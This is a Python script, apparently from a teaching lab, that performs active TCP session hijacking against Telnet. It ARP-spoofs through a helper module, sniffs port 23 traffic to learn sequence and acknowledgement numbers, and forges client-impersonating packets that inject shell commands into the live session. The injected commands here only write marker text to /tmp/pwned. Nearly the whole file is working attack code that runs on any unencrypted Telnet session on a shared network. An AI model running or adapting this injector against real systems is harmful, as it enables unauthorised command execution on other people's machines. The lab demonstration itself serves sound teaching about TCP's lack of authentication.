#!/usr/bin/env python3
"""
Phase 2: Active TCP Session Hijacking
=======================================
Monitors an active Telnet session to learn TCP sequence numbers,
then injects a forged TCP packet with a malicious command.

This demonstrates how an attacker on the same network can hijack
an unencrypted TCP session by predicting/observing sequence numbers.

Usage:
    1. Start a Telnet session from the client first
    2. Run: python3 /scripts/hijack_telnet.py

The script will:
    1. Sniff the active Telnet session to learn seq/ack numbers
    2. Craft a forged TCP packet with the correct sequence numbers
    3. Inject a malicious command into the session
    4. Verify the injection on the server
"""

from scapy.all import sniff, send, TCP, Raw, IP, conf
import sys
import time
from datetime import datetime

sys.path.insert(0, '/scripts')
from mitm_helper import start_arp_spoofing

# Disable Scapy's verbosity
conf.verb = 0

BANNER = """
╔══════════════════════════════════════════════════════╗
║       PHASE 2: ACTIVE TCP SESSION HIJACKING          ║
║       Injecting commands into Telnet session...      ║
╚══════════════════════════════════════════════════════╝
"""

# Store session information
session_info = {
    'client_ip': None,
    'server_ip': None,
    'client_port': None,
    'server_port': 23,
    'last_seq': None,     # Last SEQ from client
    'last_ack': None,     # Last ACK from client
    'server_seq': None,   # Last SEQ from server
    'server_ack': None,   # Last ACK from server
    'packets_seen': 0,
    'ready': False
}


def learn_session(pkt):
    """
    Observe packets to learn the TCP session's sequence numbers.
    We need to track both directions to craft a valid forged packet.
    """
    if not pkt.haslayer(TCP) or not pkt.haslayer(IP):
        return

    src_ip = pkt[IP].src
    dst_ip = pkt[IP].dst
    src_port = pkt[TCP].sport
    dst_port = pkt[TCP].dport
    seq = pkt[TCP].seq
    ack = pkt[TCP].ack

    session_info['packets_seen'] += 1

    # Identify client → server traffic (destination port 23)
    if dst_port == 23:
        session_info['client_ip'] = src_ip
        session_info['server_ip'] = dst_ip
        session_info['client_port'] = src_port
        session_info['last_seq'] = seq
        session_info['last_ack'] = ack

        if pkt.haslayer(Raw):
            payload_len = len(pkt[Raw].load)
            # Update expected next sequence number
            session_info['last_seq'] = seq + payload_len

        print(f"  [→] Client({src_ip}:{src_port}) → Server({dst_ip}:{dst_port}) "
              f"SEQ={seq} ACK={ack}", end="")
        if pkt.haslayer(Raw):
            try:
                data = pkt[Raw].load.decode('ascii', errors='replace')
                printable = ''.join(c if c.isprintable() else '.' for c in data)
                print(f" DATA: '{printable}'", end="")
            except:
                pass
        print()

    # Identify server → client traffic (source port 23)
    elif src_port == 23:
        session_info['server_seq'] = seq
        session_info['server_ack'] = ack

        if pkt.haslayer(Raw):
            payload_len = len(pkt[Raw].load)
            session_info['server_seq'] = seq + payload_len

        print(f"  [←] Server({src_ip}:{src_port}) → Client({dst_ip}:{dst_port}) "
              f"SEQ={seq} ACK={ack}", end="")
        if pkt.haslayer(Raw):
            try:
                data = pkt[Raw].load.decode('ascii', errors='replace')
                printable = ''.join(c if c.isprintable() else '.' for c in data)
                print(f" DATA: '{printable}'", end="")
            except:
                pass
        print()

    # Check if we have enough info to hijack
    if (session_info['client_ip'] and session_info['server_ip']
            and session_info['last_seq'] and session_info['server_seq']
            and session_info['packets_seen'] >= 10):
        session_info['ready'] = True
        return True  # Signal to stop sniffing

    return False


def inject_command(command):
    """
    Craft and inject a forged TCP packet into the Telnet session.
    
    We impersonate the CLIENT by:
    - Using the client's IP as source
    - Using the server's IP as destination
    - Using the correct seq/ack numbers we observed
    - Injecting our command as the TCP payload
    """
    print(f"\n{'=' * 60}")
    print(f"  INJECTING FORGED PACKET")
    print(f"{'=' * 60}")
    print(f"  Spoofed Source: {session_info['client_ip']}:{session_info['client_port']}")
    print(f"  Target:         {session_info['server_ip']}:23")
    print(f"  SEQ:            {session_info['server_ack']}")
    print(f"  ACK:            {session_info['server_seq']}")
    print(f"  Command:        {command}")
    print(f"{'=' * 60}\n")

    # Craft the forged IP packet
    ip_layer = IP(
        src=session_info['client_ip'],
        dst=session_info['server_ip']
    )

    # Craft the forged TCP segment with correct sequence numbers
    # We use server_ack as our SEQ (what the server expects from the client)
    # We use server_seq as our ACK (acknowledging the server's data)
    tcp_layer = TCP(
        sport=session_info['client_port'],
        dport=23,
        flags='PA',  # PSH + ACK
        seq=session_info['server_ack'],
        ack=session_info['server_seq']
    )

    # The malicious command payload
    payload = Raw(load=(command + "\r\n").encode())

    # Assemble and send the forged packet
    forged_packet = ip_layer / tcp_layer / payload

    print("[*] Sending forged packet...")
    send(forged_packet, verbose=0)
    print("[✓] Forged packet sent successfully!")

    # Send a second command to create evidence
    time.sleep(0.5)

    tcp_layer2 = TCP(
        sport=session_info['client_port'],
        dport=23,
        flags='PA',
        seq=session_info['server_ack'] + len(command) + 2,
        ack=session_info['server_seq']
    )

    evidence_cmd = "echo 'SESSION_HIJACKED_AT_" + datetime.now().strftime('%H:%M:%S') + "' >> /tmp/pwned"
    payload2 = Raw(load=(evidence_cmd + "\r\n").encode())

    forged_packet2 = ip_layer / tcp_layer2 / payload2
    send(forged_packet2, verbose=0)
    print("[✓] Evidence command sent!")


def main():
    print(BANNER)
    print(f"[*] Started at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")

    # Set up ARP spoofing to intercept client ↔ server traffic
    if not start_arp_spoofing():
        print("[!] ARP spoofing failed. Hijacking may not work.")

    print(f"[*] Step 1: Learning active Telnet session...")
    print(f"[*] Monitoring TCP port 23 for active session data...")
    print(f"[*] >>> NOW TYPE COMMANDS in the Telnet session (whoami, ls, pwd) <<<")
    print(f"[*] Waiting up to 60 seconds...\n")

    # Phase 1: Learn the session by sniffing
    try:
        sniff(
            filter="tcp port 23",
            stop_filter=learn_session,
            timeout=60
        )
    except Exception as e:
        print(f"[!] Sniffing error: {e}")

    if not session_info['ready']:
        print("\n[!] Could not learn session. Make sure:")
        print("    1. A Telnet session is active between client and server")
        print("    2. The attacker container has network access")
        print("    3. Try running phase1_telnet.sh from the client first")
        sys.exit(1)

    print(f"\n[✓] Session learned successfully!")
    print(f"    Client: {session_info['client_ip']}:{session_info['client_port']}")
    print(f"    Server: {session_info['server_ip']}:23")
    print(f"    Packets observed: {session_info['packets_seen']}")

    # Phase 2: Inject a forged command
    print(f"\n[*] Step 2: Injecting malicious command...")
    malicious_command = "echo 'HACKED_BY_ATTACKER' > /tmp/pwned"
    inject_command(malicious_command)

    # Summary
    print(f"\n{'=' * 60}")
    print(f"  HIJACKING SUMMARY")
    print(f"{'=' * 60}")
    print(f"  [✓] Observed TCP sequence numbers from live session")
    print(f"  [✓] Crafted forged packet with correct SEQ/ACK")
    print(f"  [✓] Injected command: {malicious_command}")
    print(f"\n  To verify the attack succeeded, run on the server:")
    print(f"    docker exec -it server cat /tmp/pwned")
    print(f"  Expected output: HACKED_BY_ATTACKER")
    print(f"\n  [!] This demonstrates that TCP alone provides NO")
    print(f"      encryption or authentication of data integrity.")
    print(f"{'=' * 60}\n")


if __name__ == "__main__":
    main()
